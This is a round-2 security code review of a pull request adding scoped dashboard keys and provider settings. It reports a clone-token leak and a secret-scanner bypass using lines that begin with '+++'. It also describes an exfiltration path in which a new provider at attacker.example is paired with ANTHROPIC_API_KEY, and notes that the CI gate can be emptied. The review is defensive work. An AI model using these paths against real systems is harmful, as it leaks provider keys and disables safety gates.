# Code Review: PR #34 (round 2)

## Metadata

| Field | Value |
|-------|-------|
| **Scope** | PR #34, delta `564336f..b066919` (fix commit) plus re-check of round-1 findings |
| **PR Number** | 34 |
| **Branch** | feat/engine-model-secrets-cost |
| **Base** | main |
| **Author** | techafreshh |
| **Date** | 2026-12-09 |
| **Gate** | high |
| **Recommendation** | NEEDS WORK |

## Summary

The fix commit closes both round-1 High findings in their stated form and the two Mediums. Re-checking the new routes turned up one new High: the scoped key's new `/settings` and `/models` write routes return the full merged config, including `origin_url` with its embedded clone token, which the `GET /config` redaction was added to hide.

## Round-1 findings

| # | Finding | Status |
|---|---------|--------|
| 1 | Scoped key could write config and scenarios | Fixed. Routes removed; `POST /repos/:slug/settings` takes an allowlist (`limits`, `secrets_stages`, `scheduling`, `acceptance`, `timeouts`, `merge`, `attempts`, `skip_labels`, `discoveries`, `ui`). Every one is a flag, number or label, so none reaches code execution. Scenario write is 403, lint is open. Tested. |
| 2 | Provider edit could send stored key or any env var to a new host | Mostly fixed. A `baseUrl` change now requires re-entering the key. `apiKeyEnv` is restricted to an allowlist. The smoke child gets `agentEnv` plus the one named variable and `inheritEnv: false`. A residual path remains, see Medium 2. |
| 3 | 10s idle timeout cut smoke requests | Fixed with `idleTimeout: 255`. A serial smoke over many slow models can still exceed 255s (Suggestion). |
| 4 | Leak gate matched removed lines | Fixed for `-` lines, but the fix introduced a bypass, see Medium 1. |
| S | Session scan: first 20 MB only, JSON-escaped values | Fixed (head + tail read, escaped form matched). |

## Issues Found

### Critical
None

### High Priority

1. **The scoped key still receives `origin_url`, including any clone token, from its write routes.**
   `GET /repos/:slug/config` deletes `origin_url` for the scoped key (`src/factoryd.ts:303-307`). `opsSetConfig` returns `config: merged`, which contains it, and both `POST /repos/:slug/settings` (`src/factoryd.ts` new route) and `POST /repos/:slug/models` return that object unredacted. Reproduced: in `test/models-api.test.ts` the fixture config has `origin_url: "https://x:secret-token@github.com/acme/dashsec.git"`. Adding `expect(JSON.stringify(await settings.json())).not.toContain("secret-token")` after the settings call fails, and the received body contains the token. The existing test only asserts the status code.
   The PR states that dashboard config reads redact `origin_url` because it may embed a clone token. A token that reaches the dashboard process, and any browser it serves, is the exposure that redaction was meant to prevent.
   **Fix:** apply the same redaction in a helper used by every response path for the scoped key (`/config` GET, `/settings`, `/models`). Redacting once, centrally, is safer than per route. Extend the test to assert no `secret-token` in the `/settings` and `/repos/:slug/models` bodies.

### Medium Priority

1. **The secret-leak gate can be bypassed by a line that starts with `++`.**
   `addedLines` (`src/secrets.ts`) drops every line that starts with `+++` to skip file headers. An added line whose content begins with `++` appears in the diff as `+++...` and is dropped. Reproduced with `findSecretValuesInAddedLines`: `+key=sk_live_...` is caught, `+++sk_live_...` and `+++ sk_live_...` are not. This matters because the gate exists for an agent that prints a secret into a file, including a prompt-injected one.
   **Fix:** parse hunks instead of filtering by prefix: skip lines until the first `@@` of each `diff --git` section, then take every line that starts with `+` inside hunks. Add the two cases above as tests.

2. **A provider key can still be sent to an attacker-chosen host through a new provider.**
   `apiKeyEnv` is now limited to `ANTHROPIC_API_KEY`, `OPENROUTER_API_KEY`, `ZAI_API_KEY`, `DEEPSEEK_API_KEY` plus `PDF_MODEL_KEY_ENVS`. `baseUrl` is still any https host. A scoped-key holder can add a provider `evil` with `baseUrl: https://attacker.example` and `apiKeyEnv: ANTHROPIC_API_KEY`. The smoke call then sends the real Anthropic key to that host. This is a far smaller blast radius than round 1 (no factory or GitHub credentials), but it is still key exfiltration for any holder of the dashboard key.
   **Fix (pick one):** bind each allowed env name to the `baseUrl` host(s) of the provider that already uses it, so `ANTHROPIC_API_KEY` may only be paired with the host an existing provider already points to; or restrict new-provider `baseUrl` and `apiKeyEnv` writes to the operator key and leave the scoped key with model-list edits and smoke only. At minimum, document the residual in `docs/design-decisions.md`.

### Suggestions

- The scoped key can set `merge.required_checks: []`, which disables the CI gate, and raise or zero `limits.daily_cost_usd`. Neither reaches code execution, but both weaken safety gates. If that is intended for the dashboard, say so in the docs; otherwise take `merge` out of `SETTINGS_PATCH_ALLOW` or limit it to `method` and `delete_branch`.
- `opsModelUpsert` smokes models serially. A provider with several slow models can still exceed `idleTimeout: 255`. Run the smokes in parallel (`Promise.all`) or return a job id the dashboard polls.

## Issue Count

| Severity | Count | Blocks Merge? |
|----------|-------|---------------|
| Critical | 0 | No |
| High | 1 | Yes |
| Medium | 2 | No (at gate=high) |
| Suggestions | 2 | No |

## Validation Results

| Check | Status |
|-------|--------|
| Type Check (`tsc --noEmit`, via `bun run check`) | PASS |
| Lint | N/A (repo has none) |
| Tests | PASS: 801 pass, 0 fail |

Reproductions were run in a throwaway worktree at `/tmp/pi-dark-factory-pr-34`; the modified test was reverted and the worktree removed.

## What's Good

- The fix commit answers each round-1 finding with a mechanism and a test, not a comment: an explicit allowlist route, a reserved-name check, a minimal smoke environment, and an escape-aware scan.
- `/settings` rejects unknown keys with 422 and the test covers `env.pass_env`, the exact escalation from round 1.
- Scenario lint was kept for the dashboard without giving it a write path.

## Recommendation

Fix the `origin_url` leak in the scoped key's write responses before merge; it is a small change and the reproducing assertion is above. Medium 1 is a one-function fix and should go in the same pass. Medium 2 needs a design call (host binding or operator-only provider creation).

## Audit Trail

| Artifact | Path |
|----------|------|
| Round 1 | `.agents/reviews/pr-34-review.md` |
| This Review | `.agents/reviews/pr-34-review-round2.md` |
